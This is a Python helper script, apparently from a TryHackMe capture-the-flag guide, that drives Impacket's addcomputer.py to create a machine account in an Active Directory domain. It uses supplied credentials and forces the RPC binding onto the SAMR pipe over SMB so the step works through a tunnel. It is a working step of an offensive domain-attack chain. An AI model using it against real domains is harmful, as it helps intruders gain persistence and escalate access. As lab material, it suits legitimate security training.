#!/usr/bin/env python3
# Fuente y referencia: RenatoCDM - https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4
"""Cria a conta temporária via SAMR/SMB quando EPM TCP/135 não está disponível."""

import argparse
from pathlib import Path
import runpy
import sys

from impacket.dcerpc.v5 import epm


def read_secret(path: Path) -> str:
    return path.read_text().rstrip("\r\n")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--domain", required=True)
    parser.add_argument("--netbios", required=True)
    parser.add_argument("--user", required=True)
    parser.add_argument("--password-file", type=Path, required=True)
    parser.add_argument("--computer-name", required=True)
    parser.add_argument("--computer-pass-file", type=Path, required=True)
    parser.add_argument("--dc-ip", default="127.0.0.1")
    parser.add_argument("--script", default="/usr/share/doc/python3-impacket/examples/addcomputer.py")
    args = parser.parse_args()

    user_password = read_secret(args.password_file)
    computer_password = read_secret(args.computer_pass_file)
    if not user_password or not computer_password:
        parser.error("arquivos de senha não podem estar vazios")
    if not args.computer_name.endswith("$"):
        parser.error("computer-name deve terminar em $")

    # A porta 135 do EPM não atravessa o túnel. Use o pipe SAMR via SMB/445.
    epm.hept_map = lambda *unused, **unused_kwargs: rf"ncacn_np:{args.dc_ip}[\pipe\samr]"
    sys.argv = [
        args.script,
        f"{args.domain}/{args.user}:{user_password}",
        "-method", "SAMR",
        "-dc-ip", args.dc_ip,
        "-domain-netbios", args.netbios,
        "-computer-name", args.computer_name,
        "-computer-pass", computer_password,
    ]
    runpy.run_path(args.script, run_name="__main__")


if __name__ == "__main__":
    main()
